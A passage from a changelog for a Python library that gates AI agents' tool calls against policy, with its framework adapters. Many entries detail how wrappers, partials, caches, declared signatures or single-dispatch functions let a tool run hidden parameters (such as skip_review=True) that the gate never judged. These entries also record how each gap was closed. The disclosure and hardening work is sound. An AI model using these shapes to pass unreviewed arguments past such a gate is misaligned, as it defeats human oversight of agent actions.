    `{'limit': 5}`, ran `region='eu'`). The walk now raises the new public
    `recusal.invocation.BoundArgumentKept`, a subclass of `ValueError`, when a bound
    argument is taken on a wrapper by a named parameter, would fill, on the function
    that wrapper reaches, a parameter of ANOTHER name, and the LAST parameter the bound
    arguments would fill there has a default and is not given by name (the tool does not
    declare it, or a wrapper on the way that passes the call on, read by the walk or held
    by a decorator, takes it by name itself and so keeps the keyword); the message names
    both parameters and what to do, and `unsupported_signature` returns it. The name
    goes with the argument down the walk, through every callable that takes it in
    `*args` and names nothing for it, so the free function is refused bare and under any
    number of layers that only pass arguments on: a `(*args, **kwargs)` wrapper, a
    class-based decorator, a caching decorator, a `functools.partial` (review round
    seven: with one such decorator on the free function the method was accepted again).
    The doubt goes with it: it goes to every argument bound after the
    doubted one, and stays with the same arguments further in until a callable settles it
    (the last parameter they fill there has no default and is not given by name, so a
    call that had kept an argument fails there). A parameter that is given by name, on
    a callable that passes the call on to nothing, is not refused for this: it is
    judged whatever a wrapper above keeps. (On a callable that passes the call on, it
    is refused: review round nine, below.) *Read as before:*
    an ordinary bound method, decorated or not, cached, a `classmethod`, a wrapper that
    takes `(*args, **kwargs)`, one that takes the argument under the same name
    (`def wrapper(self, *args, **kwargs)` over a method), a facade that hands its
    receiver on to a method, a wrapped function whose parameter has no default
    (`self`), and, on Python 3.9, a pass-through decorator over the BOUND delegating
    method, which `inspect.signature` shows there with every parameter of the free
    function. *Refused although it runs correctly, and accepted by 0.15.0:* a wrapper
    with the signature of the one that keeps the argument cannot be told from it, because
    the walk reads parameters and not bodies. So a tenant-scoped facade that passes a
    value of its own in the argument's place
    (`def search(self, *args, **kwargs): return search(self.tenant, *args, **kwargs)`
    under `functools.wraps(search)`, where `tenant` has a default) is refused, and the
    message says that a wrapper which runs correctly is refused too. So are a wrapper
    that hands the argument on to a function that calls it otherwise
    (`def wrapper(client, *args, **kwargs): return f(client, *args, **kwargs)` over
    `def f(session=None, limit=10)`, bound by a `functools.partial`), a
    `functools.partial` that binds a defaulted parameter of a method whose decorator
    calls the receiver otherwise than the method does (`instance` over `self`), and
    bound arguments under a doubt that are more than the function has parameters for,
    where its last one has a default. The remedy for each: register a plain function
    that names every parameter the tool takes and calls the facade.
    *Not found, by design:* a wrapper that takes the bound
    argument in `*args` and drops it in its body, and one that takes it under the same
    name and does not hand it on (a method that takes `self` and wraps another class's
    method without passing its own object).
  - *Fixed in this change before release:* the `partialmethod` check asked
    `isinstance(..., functools.partialmethod)` of every callable, so a process in which
    another object stands under that name refused every tool. See the entry above.
  - `recusal-pydantic-ai` had rules of its own for the first and the last of these and
    keeps its reasons for them; it now refuses the other two through the kernel.
    `recusal-crewai`, which reads a tool with a walk of its own, had all four: beside a
    kernel later than 0.15.1 it asks the kernel's walk and holds every level it returns
    to the schema. Beside 0.15.1 or older it has them still, and its page says so.
  - `recusal-crewai` also did not refuse a forwarding wrapper that names a parameter
    the function it wraps takes too (`def wrapper(*args, limit=1000, **kwargs)` around
    `def fetch(query, limit=10)`: judged `limit=5`, ran `limit=10`), which the kernel
    has refused since 0.15.0. Its own walk now refuses it, beside every kernel.
  - `UnreadCache` has a reason of its own in `recusal-pydantic-ai`, `recusal-langgraph`
    and `recusal-crewai` (it is a `HiddenWrapper`, and was reported as a decorator that
    holds a second wrapper), and reaches `recusal-openai` and `recusal-google-adk` as the
    kernel's own words.
  - The module globals a wrapper names are looked up by name, and the names are found
    once for each code object: a walk no longer passes over the namespace. In a module
    of 5,000 globals, on 3.12, a wrapper that names one global is walked in about 21
    microseconds (it was about 280, and 0.15.0 takes 16), and five such
    decorators stacked in about 53 (it was about 1,320; 0.15.0 takes 37).
    Any wrapper that names a global paid the pass, one written inside a decorator
    included (a logger, `time`, a helper).
  - Run on Python 3.9 to 3.15, 3.14 free-threaded included.
- **Kernel: what review round seven found in the change above, closed before release.**
  Nothing that 0.15.0 refused is now accepted, and the bound methods and partials of the
  standard library and of the third-party packages the review had installed are read as
  0.15.0 reads them (on Python 3.12; run again after round eight, with the same result).
  - *A bound argument kept, under layers.* See "a bound argument a wrapper takes under
    another name" above: a delegating method was accepted again as soon as the free
    function wore one decorator that passes its arguments on (judged `{'limit': 5}`, ran
    a first parameter no signature showed). Refused now under any number of such layers.
  - *A cache named again, over a method.* See "a `functools.lru_cache` wrapper that
    names one function and calls another" above: over a method, a cache that calls a
    `functools.partial`, a callable object or a second cache was read by its name
    (judged `{'query', 'limit'}`, ran a wrapper's `skip_review=True`). It is read as what
    it calls.
  - *The import.* `import gc` at the top of the module raised where a process had put
    None in `sys.modules` under that name, and 0.15.0 imports there. The two imports
    0.15.0 did not make are guarded, and made when the module is imported, never at a
    walk: a walk can be the first thing a worker thread does, and an import there would
    wait on the import lock of whichever thread holds it.
  - *A listing a hook stops, and a replaced `gc.get_referents`.* An audit hook that
    stopped the listing with a `BaseException` stopped every tool with a cache, and
    another function of `gc` under the name refused every one; 0.15.0 reads them all.
    Both now leave the cache read by its name.
  - *A listing a collection interrupts.* `list(d.items())` is not one step on Python
    3.9 to 3.11 and could raise out of the walk; it is made again. See "nothing held is
    run" above.
  - *What is kept between walks* is no longer a `weakref.WeakKeyDictionary`, whose
    Python code and callbacks ran during a walk and which a stand-in under that name
    could replace. See the cache entry above.
  - *A reason for a callable object that defines `__get__`.* `inspect.signature` shows
    no signature for an object whose class defines `__get__` (it takes it for a method
    descriptor of a built-in type), and the walk, which now follows a
    `functools.partial`'s own `__wrapped__`, refused a decorator written as
    `functools.wraps(f)(functools.partial(helper, f))` over such an object as "its
    signature cannot be inspected". The walk raises the same `ValueError` as before,
    and its message, which `unsupported_signature` returns, now says the cause and what
    to do: register a plain function that calls the object, or give the class no
    `__get__`. No exception class is added for it, so a gate that names the class of
    what the walk raised goes on naming `ValueError`.
  - Run on Python 3.9 to 3.15, 3.14 free-threaded included.
- **Kernel: what review round eight found in the change above, closed before release.**
  Nothing that 0.15.0 refused is now accepted.
  - *A kept bound argument moves the ones bound after it.* See "a bound argument a
    wrapper takes under another name" above. The walk tested the parameter the kept
    argument would fill, which has no default in
    `def search(tenant, region="eu", limit=10)`, while the parameter left without a
    value is the one the LAST bound argument would fill: declared `(limit=10)`, judged
    `{'limit': 5}`, ran `region='eu'`. Refused now for a `functools.partial` of the
    delegating method, a `functools.partialmethod` of it, one partial that binds the
    object and the argument, two partials merged, a `classmethod`, a callable object's
    `__call__`, a method of a method, and a wrapper that keeps a context under a
    partial. Found while closing it, and closed: with a wrapper between the facade and
    the function that takes the next argument under the function's own name and hands
    it on, one partial that binds both was still accepted.
  - *A false refusal on Python 3.9 only.* A pass-through decorator over the bound
    delegating method is shown by 3.9's `inspect.signature` with every parameter of the
    free function, a call judged by those names runs with them, and 0.15.0 accepts it;
    it was refused with a reason that was not true of it. A parameter the tool declares
    is no longer refused for a kept argument, unless a wrapper on the way that passes
    the call on takes that parameter by name itself (or is the callable that has it:
    round nine, below): two delegating methods under a
    wrapper that keeps `limit`, applied directly or held by a decorator, were accepted on 3.9 by the first form of this fix
    (judged `limit=5`, ran the function's own default), because the walk had bound the
    second receiver to the function's `limit` and the rule that refuses a kept name no
    longer saw it. Found by the generated shapes on 3.9, and closed: it is asked at the end of the walk, where the wrappers held are known.
  - *A refusal of code that runs correctly, kept and stated.* A facade that passes a
    field of its object in the bound argument's place has the signature of the facade
    that keeps the argument. The refusal stays, in the safe direction; the entry above,
    the message and `BoundArgumentKept` now say so, with the remedy.
  - *The weak reference type.* What stands under `weakref.ref` was used if it was any
    type C code defines: with `type`, `str` or `bool` put there before the first walk,
    the walk of every tool that wears a `functools.wraps` decorator raised `TypeError`
    from the second time on. Only the interpreter's own weak reference type is used
    now, and with another under the name nothing is kept and every tool is read as
    0.15.0 reads it.
  - *A cache laid out another way is refused outright.* Where what a cache refers to is
    not laid out as either known way, the name stood if the named function was among
    what is listed, which proves nothing about what the cache calls. No supported
    interpreter lays it out another way; one that did would now get `UnreadCache`.
  - *Two costs, stated* in the cache entry above: the first walk of a new cache on a
    free-threaded build, and the memory dead entries hold until the next sweep.
  - *Said more exactly:* what importing the module can raise, what a hidden wrapper
    reached through a proxy is (not found), and the count of packages scanned, which
    was given as 90 and was not verified to the number.
  - *Simpler.* Seven simplifications the review listed are applied
    (one reason for the refusals that say their own cause, one form for "no weak
    reference type", the rebound callable built in one place) and behave as before,
    but for the cache laid out another way.
  - Run on Python 3.9 to 3.15, 3.14 free-threaded included.
- **Kernel: a signature declared on the class of what a method binds is refused.**
  Accepted by 0.15.0 too, and found while a simplification of the change above was
  tried (it was not kept: `docs/REVIEW-LOG.md`). `inspect.signature` reads a bound
  method of a callable object as the object: the `__signature__` its class declares,
  less the receiver. The walk refused a declared signature on a callable, on a
  `functools.partial`'s function and on a callable object's `__call__`, and looked at a
  method only through the attributes it shows, which are those of what it binds and
  not those of that object's class. So a class-based decorator that declares a
  signature on its class (a `__signature__` property) and is bound as a method was read
  as the signature it declared: one that shows `(query, limit=10)` over a function with
  `skip_review=True` was judged `{'query', 'limit'}` and ran `skip_review=True`. That
  held for an object bound by its own `__get__` (`types.MethodType(self, obj)`), by
  `types.MethodType` directly, by a `classmethod`, as a method of a method, and under
  a `functools.wraps` wrapper used as a method. (A signature declared on the object's
  `__call__` was refused already, when the walk reached that method.) The walk now
  looks at what a method binds as it looks at the method itself (its own `__dict__`,
  its class, a `functools.partial`'s function, a callable object's `__call__`, a
  method of a method in turn) and raises
  `DeclaredSignature`, or `PartialMethodSignature` for the mark of a
  `functools.partialmethod` found there; `unsupported_signature` returns "it declares
  a signature that is not its own". Nothing that 0.15.0 refused is now accepted.
  - *Refused although it runs correctly, and accepted by 0.15.0:* the walk does not
    compare a declared signature with the function behind it, so a bound object that
    declares a signature is refused whatever the signature says, one that declares the
    true parameters included. Among them: a `functools.wraps` wrapper, used as a
    method, of a `toolz.curry` object (its class declares `__signature__`); and a
    method over a `functools.lru_cache`
    wrapper that is named for the method (`functools.wraps(method)` over the cache)
    and calls such an object, where the tool shows every parameter of the method and a
    call judged by them runs with them. The remedy for each: register a plain function
    that names every parameter the tool takes and calls the object.
  - *Read as before:* a plain bound method, a `classmethod`, a method under
    `functools.wraps`, a method over a cache, a class-based decorator that declares
    nothing, and a method whose RECEIVER's class declares a signature (a model class):
    the receiver is not looked at. A method of a method is not counted as one wrapper
    more, so no depth of them is refused for this.
  - *A reason that changed.* A `functools.partial` of a `functools.partialmethod` read
    from its class is refused as a `functools.partialmethod`. Under a decorator that is
    itself a bound method (`functools.wraps` on a method of a holder object) it was
    refused for a parameter that is not annotated or is variadic: what that method
    binds is looked at now, and it gets the partialmethod reason there too.
  - *Not found, by design:* a signature declared on a wrapper a callable only holds
    (see the hidden wrapper above: a held wrapper is judged by its parameters alone).
  - Run on Python 3.9 to 3.15, 3.14 free-threaded included.
- **Kernel: what review rounds nine to fifteen found in the changes above, closed
  before release.** Each of these is accepted by 0.15.0 as well. Run on Python 3.9 to 3.15,
  3.14 free-threaded included.
  - *A bound argument handed on by keyword.* See "a bound argument a wrapper takes
    under another name" above. A facade that hands its tenant on BY KEYWORD
    (`def search(self, *args, **kwargs): return capped(*args, tenant=self.tenant,
    **kwargs)`, under `functools.wraps(capped)`) over a wrapper that has a leading
    parameter of its own and keeps it (`def wrapper(limit=100, *args, **kwargs):
    return function(*args, **kwargs)`): the walk binds the facade's receiver to that
    leading `limit`, so it read the wrapper as taking nothing by that name, while in
    the call the receiver never reaches it and the judged `limit` does. Declared
    `(limit=10)`, judged `{'limit': 5}`, ran `limit=10`; through
    `recusal_openai.judge_and_run` the same. With a leading parameter that has no
    default: judged `region='us'`, ran `region='eu'`. Refused now with
    `BoundArgumentKept`: bound arguments under a doubt, where the last parameter they
    would fill is one the tool declares and the callable that has it passes the call
    on (`*args` or `**kwargs`). Refused for a method, a `classmethod`, and with
    pass-through decorators between or over them. *Read as before:* a facade that
    hands its argument on, by position or by keyword, to a function that passes the
    call on to nothing.
  - *The same, with the keeping wrapper held* (round ten). A method decorator that
    applies the keeping wrapper inside itself, hands its tenant on to it by keyword and
    names the function as `__wrapped__`
    (`held = capped(function)` ... `return held(*args, tenant=self.tenant, **kwargs)`):
    the rule above is made where the walk binds an argument, which a held wrapper is
    never reached by, and the held wrapper's leading `limit` was left out as the place
    of the receiver. Declared `(limit=10)`, judged `{'limit': 5}`, ran `limit=10`.
    Refused now with `HiddenWrapper`: a held wrapper that passes the call on, whose
    leading parameter in the place of a bound argument is one the tool declares, or
    (round eleven) one of its own that has a default: with
    `def wrapper(skip_review=True, *args, **kwargs)` held the same way, nothing fills
    `skip_review`, and the wrapper ran with a default the tool does not show.
    And (round fourteen) a held wrapper that passes the call on to NOTHING, where
    such a parameter has a default the tool does not declare: a method decorator that
    holds `def wrapper(tenant="public", limit=10): return function(tenant, limit)`
    and keeps its receiver ran `tenant='public'`. A name the framework injects is not
    excepted from this, as it is not for a wrapper the walk reads.
    *Read as before:* a held wrapper whose leading parameter is the receiver's own
    (`self`, which no tool declares and which has no default), and one that passes
    the call on to nothing and takes there a name the tool declares: it runs with the
    judged keyword.
  - *A signature only the lookup finds.* `inspect.signature` asks the callable for
    `__signature__`. The check looked in the callable's `__dict__` and on its class,
    so it did not see one a class answers for in `__getattr__` or `__getattribute__`:
    a forwarding proxy with a plain `__call__` over a function that declares one
    showed `(query, limit=10)` and ran `skip_review=True`. The check now makes the
    lookup `inspect.signature` makes. Asking runs what the class of a callable on the
    walk defines for the names asked: `__signature__`, and `__text_signature__` and
    `__code__` for the two entries below. Where that raises anything but
    `AttributeError`, the callable is refused as one that cannot be inspected.
    `inspect.signature` raises there too for `__signature__`; for `__text_signature__`
    it does from Python 3.13, and before that it does not ask an ordinary callable
    object for it, so such an object, which 0.15.0 reads, is refused on 3.9 to 3.12.
  - *A text signature.* `inspect.signature` reads `__text_signature__`, the attribute
    the interpreter uses for callables written in C, wherever Python code sets one:
    on a plain function (Python 3.9 to 3.15), and so on a method, a
    `functools.partial`, a cache, a `staticmethod` and a `functools.wraps` wrapper of
    one; on an object whose class defines `__get__`; and, from Python 3.13, on any
    callable object. The check did not look for it. The review found the object whose
    class defines `__get__`; the plain function and the rest were found while closing
    that. `f.__text_signature__ = "(query, limit=10)"` on
    `def f(query, limit=10, skip_review=True)` showed two parameters and ran
    `skip_review=True`. A text that is declared is refused now with
    `DeclaredSignature`, on every Python, also where that Python would not read it
    (which callables it reads so has changed between versions). The text of a
    callable written in C is its own and is not refused, bare or bound as a method: it
    is told by where the lookup finds the name (the accessor the interpreter defines
    on the callable's type, with nothing in the callable's own `__dict__`; a method
    is asked as what it binds).
  - *An object that looks like a function* (round ten). `inspect.signature` reads a
    callable object that shows a code object, a name and defaults (`__code__`,
    `__name__`, `__defaults__`) as a function, from those, in place of its `__call__`.
    The walk read the `__call__` as well, so no parameter could be hidden, but a
    default could: shown `limit=10`, ran `limit=999999` when the call left it out. An
    object called through a `__call__` written in Python that shows a code object and
    names nothing as `__wrapped__` is refused now with `DeclaredSignature`. *Read as
    before:* a transparent proxy, which shows the code of what it wraps and names it
    as `__wrapped__` (`inspect.signature` follows that first, and so does the walk),
    and a function a C extension builds.
  - *A signature declared on a wrapper the walk looks through.* `inspect.signature`
    stops at a `__signature__` set on a `functools.lru_cache` wrapper itself, or on a
    `staticmethod` object, and reads it in place of the function underneath. The walk
    looked through those wrappers without asking them. The function under them was
    still read, so no parameter could be hidden, but a default could: shown
    `limit=10`, ran `limit=999999` when the call left it out. Found while closing the
    two above. They are asked now, a method over a cache included.
  - *A refusal that was not true, ended.* A callable object whose METACLASS declares
    `__signature__` shows none itself, and `inspect.signature` reads its `__call__`.
    It was refused with "it declares a signature that is not its own", and the entry
    above had extended that to such an object bound as a method. It is read now, by
    the parameters of its `__call__`. The same for a class whose `__signature__` is a
    property that raises `AttributeError` for the instance: `inspect.signature` finds
    none there either. These are the two shapes 0.15.0 refused that are accepted, and
    every parameter their call takes is read and judged. (Each earlier entry's
    "nothing that 0.15.0 refused is now accepted" is said of its own change.)
  - *Refused although it runs correctly:* a callable that declares a text signature,
    answers for `__signature__` in a hook, or looks like a function, whatever the
    declaration says; and a facade that hands its argument on, by keyword or by
    position, to a wrapper, read or held, that takes the judged name in the bound
    argument's place and does hand it on, or whose leading parameter has a default
    and does receive the bound argument by position
    (`def wrapper(self=None, *args, **kwargs)` held by a method decorator, or
    `def wrapper(session=None, *args, **kwargs)` under a `functools.partial` that
    binds the session); and a `functools.partial` that binds, by position, the
    defaulted first parameter of a function whose decorator HOLDS a wrapper that
    names that parameter again (the same partial over a decorator the walk reads
    through `__wrapped__` is read). The walk reads parameters, not bodies. The remedy for
    each: register a plain function that names every parameter the tool takes.
  - *Said more exactly.* `detached` "calls no function written in Python for a value"
    with one exception it has always had, now stated: telling a value's type compares
    the type with each supported one, and a class whose metaclass defines `__eq__`
    answers that comparison. And a caller that counted on the `RecursionError` is
    named in the `detached` entry above: `recusal-pydantic-ai`.
  - *Not found, by design, and stated for the first time* (round eleven): the walk
    compares the NAMES each callable takes, not their defaults. A wrapper that
    declares the tool's parameters again with another default
    (`@functools.wraps(f) def wrapper(query, limit=999999): return f(query, limit)`
    over `def f(query, limit=10)`) shows `limit=10` and runs `limit=999999` when the
    call leaves `limit` out. A caller that fills every default from the signature the
    tool shows and passes each by name, as `recusal-openai` does, runs what it
    judged. The declarations refused above (a `__signature__` on a cache, an object
    that looks like a function) can hide a default the same way; they are refused
    because a declared signature is refused wherever it stands, not because defaults
    are compared.
  - *The same, where no wrapper names the bound argument* (round twelve). A facade
    that takes its receiver in `*args` (`self, rest = args[0], args[1:]`) and hands
    the tenant on by keyword raises no name doubt, and the rule above acted only
    under one. Over the keeping wrapper: judged `{'limit': 5}`, ran `limit=10`; over
    `def wrapper(skip_review=True, *args, **kwargs)`: ran `skip_review=True`. A
    wrapper the walk reads now gets the rule a held one gets: where it passes the
    call on, and any parameter the bound arguments would fill on it is one the tool
    declares or has a default, it is refused with `BoundArgumentKept`, doubt or no
    doubt. Any parameter, not the last (round thirteen): with two arguments bound by
    one `functools.partial` and both handed on by keyword, over
    `def wrapper(limit, context, *args, **kwargs)`, the last place is a required name
    of the wrapper's own and the first is the judged one. Judged `{'limit': 5}`, ran
    `limit=10`.
  - *The family of the bound argument, in one sentence* (the reviewer's, round
    eleven): the walk knows the place of a bound argument only at the callable that
    binds it; at each callable further in that passes the call on, read or held, it
    takes the argument to arrive by position in the leading parameter, and a wrapper
    that hands it on by keyword, or keeps it, leaves that parameter to the judged
    keyword or to its own default. What is refused now: on a callable that passes
    the call on, read or held, a leading parameter in a bound argument's place that
    the tool declares or that has a default (on a held one, but for the places a
    `functools.partial` or a method directly over it fills itself); and on a callable
    that passes the call on to nothing, such a parameter with a default the tool does
    not declare: on a held one always, and on one the walk reads where a wrapper
    above took the argument under another name.
    *Still not found, by design:* a wrapper the walk reads that takes the bound
    argument in `*args`, or under the very name the function has for it, and keeps it
    or hands it on by keyword, over a function the walk reads that passes the call on
    to nothing, where a parameter the bound arguments would fill there has a default
    the tool does not declare (the first, or a later one: a kept argument moves the
    ones bound after it). It has the signature of a `functools.partial` that binds a
    defaulted parameter of a decorated function, which is ordinary and is read.
    Refusing bound arguments wherever they would fill a defaulted parameter was tried
    and not kept for that reason (`docs/REVIEW-LOG.md`).
- **Adapters: the refusals the kernel's walk makes by name are reported as what they
  are, and the same `partialmethod` gap is closed in `recusal-crewai`.** Not released;
  each package changed still allows `recusal` 0.15.0, which has neither `HiddenWrapper` nor
  `DispatchedAtCallTime`, and handles a stand-in there that nothing raises.
  - `recusal-pydantic-ai`: beside a kernel with `DispatchedAtCallTime`, a
    single-dispatch tool was refused as "the function this tool runs, or a decorator on
    it, cannot be inspected", because the kernel's walk raised before the gate's own
    check was asked. It is refused with the gate's own reason for a single-dispatch
    function again, and a `HiddenWrapper` with a reason that says a decorator holds a
    second wrapper, names the parameter, and says what to do.
  - `recusal-langgraph` (and `recusal-langchain`, which gates through it): the two were
    reported as "cannot be inspected for its parameters (HiddenWrapper)", with a
    class-based descriptor as the example. Each now has its own reason and remedy.
  - `recusal-openai`, `recusal-google-adk`: the kernel's reason is passed on with what
    the kernel found and what to do, added only when the walk raises that very reason.
  - A `PartialMethodSignature` has a reason of its own in `recusal-pydantic-ai` and
    `recusal-langgraph` (it was "cannot be inspected", in LangGraph with a class-based
    descriptor as the example), and reaches `recusal-openai` and `recusal-google-adk` as
    the kernel's own reason, in place of "not annotated". `recusal-crewai` raises and
    reports its own, beside every kernel.
  - `recusal-crewai` reads a tool with a walk of its own, which had the `partialmethod`
    gap (judged `{'amount': 5}`, ran a wrapper's `force=True`): it refuses the same
    mark. That walk follows `__wrapped__` alone, so it also found neither a decorator
    that holds a second wrapper nor a single-dispatch function; the gate now asks a
    kernel that has the two refusals for exactly those, and refuses with the cause.
    Beside `recusal` 0.15.1 or older, neither is found.
  - `recusal-openai-agents` and `recusal-openai-agents-mcp` are not changed here.

## [0.15.1] - 2026-11-23

A PATCH release of the kernel under `STABILITY.md`: one correctness fix in the audit log,
under Fixed below. `AuditLog.append` handed the same mutable entry to every sink, to the
`entries` mirror and to its caller, so a sink or a caller that changed it changed what the
others held; each now gets a copy of its own. The file on disk was never affected. No
verdict, decision path, reason string of the frozen kernel or import path changed. Under
`recusal/`, 0.15.1 differs from 0.15.0 in `recusal.audit` and the version string.

Everything else listed here was added to the repository since 0.15.0 and is not part of
the `recusal` wheel: the adapter packages, each a separate distribution on PyPI under its
own version and tag, and documentation. Since 0.15.0 every adapter has had a release, most
of them security releases, listed under Security and Changed below: `recusal-crewai`
0.2.2, `recusal-google-adk` 0.2.1, `recusal-langchain` 0.2.0, `recusal-langgraph` 0.3.0,
`recusal-openai` 0.2.2, `recusal-openai-agents` 0.2.1, `recusal-openai-agents-mcp` 0.2.0
and `recusal-pydantic-ai` 0.2.0. If you gate one of those frameworks, upgrade that
package.

### Added

- **The `recusal-google-adk` wheel is checked on its minimum Python.** CI builds the
  wheel once and installs those same files on Python 3.12 and on the package's declared
  minimum, read from `pyproject.toml`; both environments run the smoke test, `pip check`
  and the installed-package type check, and a test holds the job to that. Thanks to
  @hananbahi527 for the work (#310, the first part of #262).
- **The review tooling for `recusal-openai` is in the repository, and its README says
  what was tested.** `tools/review/openai/` holds the three scripts the numbers come
  from: `corpus.py` runs a generated corpus of model output through the plain and the
  audited loop and compares them, `keyword_matrix.py` calls the three entry points
  with every combination of the recording keywords, and `mutate.py` switches one
  check off at a time in a temporary copy of the checkout and runs the package's
  tests against it. Each prints one line of counts and exits with status 1 on any
  finding. `docs/REVIEW.md` says what a review round is, the threat model, each
  method, how to reproduce each number and what none of it shows, and the package's
  README has a "How it was tested" section. `tests/test_review_tooling_openai.py`
  holds every number on both pages to what the scripts compute, and both OpenAI lanes
  run it. No change to the gate, and no release.
- **A review log, package by package.** `docs/REVIEW-LOG.md` records each review round of
  the kernel and the eight adapters: what it found, what changed, what is still open, and
  where help is welcome, each statement with the commit, test or changelog entry that
  backs it. The commits of the rounds of branches merged as one commit are kept on the
  `review-history/*` branches.

### Changed

- **Every page says what Recusal does not enforce.** Recusal judges the tool calls that
  reach a gate; it does not stop an agent that can reach a resource another way. The
  kernel README says so under its status line, and each adapter page, which is its PyPI
  page, says so just before its Status, with the layers to put around it and a link to
  the limits in full in SECURITY.md. A test keeps the paragraph on all nine pages. The
  adapter pages reach PyPI with each package's next release.

- **`recusal-crewai` 0.2.2: it requires a CrewAI that does not install `chromadb`, and
  every function is annotated.** No change to the gate: it is the one 0.2.1 shipped,
  and its tests pass unchanged on `crewai` 1.15.44. The floor rises to
  `crewai>=1.15.42` (see Security below). The functions that had no annotations have
  them, and CI checks the installed wheel with `--disallow-untyped-defs
  --disallow-incomplete-defs`, so the package's inline types are complete. Thanks to
  @hananbahi527 for the work (#303). The README, which is the PyPI page, carries the
  website and OpenSSF Scorecard badges and a Status section that says what review the
  adapter has had.

- **`recusal-google-adk` 0.2.1: every function is annotated, and its page shows where the
  project stands.** No change to the gate: it is the one 0.2.0 shipped. The three
  functions that had no annotations have them (the `Finding` contract, the callback's
  return type and the SDK's own `BeforeToolCallback`), and CI now checks the installed
  wheel with `--disallow-untyped-defs --disallow-incomplete-defs`, so the package's
  inline types are complete. Thanks to @hananbahi527 for the work (#301). The README,
  which is the PyPI page, carries the website and OpenSSF Scorecard badges and a Status
  section that says what review the adapter has had.

### Fixed

- **An audit sink, or the caller of `append`, could change what another sink received
  and what the log kept in memory.** `AuditLog.append` handed one entry dict to every
  sink in turn, kept that same dict in `entries`, and returned it. A sink that changed
  its argument without raising (one that uppercased `entry["action"]["tool"]` to format
  it, say), a sink that kept its argument and changed it later, or a caller that changed
  the returned entry therefore changed the entry the next sink was handed and the one in
  `entries`: that sink's record and `verify(log.entries)` then failed verification, or
  held a value nobody adjudicated, with no error raised. On a file-backed log a sink that
  rewrote `entry["hash"]` also set that process's `last_hash` until the next append read
  the head back from the file. Sinks have behaved this way since they were added in
  0.6.0, and the returned entry has been the retained one since the audit log first
  shipped in 0.1.0. Now each sink is handed a copy of its own, decoded from the line the
  file stores, with the same `seq` and `hash`, and `append` returns another copy to its
  caller, so nothing a sink or a caller does to its entry, at once or later, reaches
  another sink, `entries`, the head, or the returned entry. Each copy is the stored form
  and verifies on its own. **The file was never affected:** the line is written before
  any sink is called and was never rewritten, so an on-disk chain verified throughout
  and existing logs are unchanged. Order and failure handling are as they were: the file
  is written first, sinks are called in order inside the append lock, and a sink that
  raises fails the append. The cost is one decode of the entry per sink and one for the
  returned entry when `entries` is kept (an in-memory log also encodes the entry once).
  Code that relied on `append` returning the very object held in `entries`
  (`log.append(...) is log.entries[-1]`) now gets an equal dict that is a different
  object.

### Security

- **`recusal-openai-agents` 0.2.1: every `functools.singledispatch` function is refused
  as a tool, registered or not, and so are a `functools.partialmethod` and a
  `weakref.proxy`.** Found by review rounds five and six; round five's items were stated
  as open on the 0.2.0 package page. Reproduced on `openai-agents` 0.24.0.
  - A single-dispatch tool with nothing registered was accepted, and the guardrail
    looked at its registry again on every call. The SDK checks every call of a model
    turn before any tool body runs, so an implementation registered during a turn, by
    another tool call of it or by the tool's own first use, ran for a later call of that
    turn with a parameter no policy saw (judged `{target, overwrite}`, ran with
    `recursive=True`). A `functools.singledispatch` function and a
    `singledispatchmethod` are now refused when the agent is built, whether or not
    anything is registered, with a `TypeError` that names the cause and what to do:
    register one plain function as the tool and branch on the type inside its body (a
    single-dispatch function called from that body is not read). **This refuses tools
    0.2.0 accepted**: a single-dispatch function with nothing registered.
  - A dispatcher that is a callable object's `__call__` was not found under a
    `functools.wraps` wrapper, and its registered implementation ran with its own
    default. The question is now asked of every callable the gate's walk reaches (the
    function, a `functools.partial`'s function, a bound method's function, the function
    under a `staticmethod` or a `classmethod`, what `__wrapped__` names, a callable
    object's `__call__` and the callable a `functools.partialmethod` holds). A test
    holds that every step the 0.15.0 kernel's walk takes from one callable to the next
    (`recusal.invocation._next_callables`) is among them; the gate's walk also steps
    into a partialmethod and into the `__wrapped__` a `functools.partial` carries,
    which that kernel's walk does not, so a parameter of a wrapper under such a
    partial is still not held to the tool's schema (open, stated on the page). A walk
    that does not finish,
    and a callable the question cannot be asked of, are refused.
  - A `functools.partialmethod` hid the callable it holds (round six, and in 0.2.0).
    Read from a class, or from an object when the callable it holds has no `__get__` (a
    class-based decorator's instance; a `functools.partial` up to Python 3.13), a
    partialmethod is a function of `functools`' own, and `inspect` reads the held
    callable's parameters as that function's. Neither the gate nor the kernel's walk
    read what is under the held callable: a single-dispatch function there ran its
    registered implementation, and a wrapper there ran its own parameter, with a value
    no policy saw (judged `{sql, force}`, ran with `dry_run` at its default). A callable
    the call reaches that is or carries a partialmethod is now refused when the agent
    is built, whatever the partialmethod holds, and a single-dispatch function under it
    is named as that. **This refuses tools 0.2.0 accepted**: a partialmethod over a
    plain function read from its class, and one over a class-based decorator. A
    partialmethod over a plain method read from an object is a `functools.partial`,
    which the SDK refuses itself. Register a plain function that calls it.
  - A `weakref.proxy` of a single-dispatch function was accepted (round six): the walk
    read `__wrapped__` through the proxy and stepped past the dispatcher. A weak proxy
    anywhere among the callables the call reaches is now refused. **This refuses tools
    0.2.0 accepted**: a weak proxy of a plain function.
  - A dispatcher was recognised by one code object read when the package was imported.
    After `importlib.reload(functools)` a new dispatcher was not recognised; with
    `functools.singledispatch` replaced before the import, an earlier dispatcher could
    pass, and a replacement with no `__code__` made the import raise. A dispatcher is
    now recognised in three ways, any one of which is enough: by that code object, as
    read at import and as `functools` stands at the check; by how `functools` builds
    the function (its closure holds a `dispatch` function whose closure holds a
    `registry` dict beside a `dispatch_cache` and a `cache_token`, which every
    dispatcher has on Python 3.10 to 3.15); and by a `registry` that is exactly a
    `types.MappingProxyType` beside a callable `dispatch` and a callable `register`.
    These tests read the object's type, its closure cells and, with
    `inspect.getattr_static`, its attributes, so they run no property and no
    `__getattr__` of the object (an `isinstance` test among them reads `__class__`). The
    walk that finds the callables is another matter: it reads `__wrapped__` the ordinary
    way, as the kernel's walk and `inspect.signature` do, so a `__wrapped__` property or
    a `__getattr__` of a callable object does run when a tool is checked. The import
    reads the code object without raising, whatever stands at
    `functools.singledispatch`. A `functools.wraps` wrapper over a dispatcher carries a
    copy of its attributes and is refused with it; a service object with a `dispatch`
    method and a `registry` that is not a mapping proxy is still gated, and so is an
    event bus whose function closes over a `dispatch` function and a `registry` dict
    (round six: the closure test without the two other names refused it as a
    single-dispatch function).
  - Should the kernel's walk itself refuse a dispatcher (`DispatchedAtCallTime`, in a
    kernel later than 0.15.1), the tool is refused with the same reason, not as
    "cannot be inspected". The same holds for a wrapper that holds a second wrapper
    (`HiddenWrapper`) and for a callable read through a partialmethod
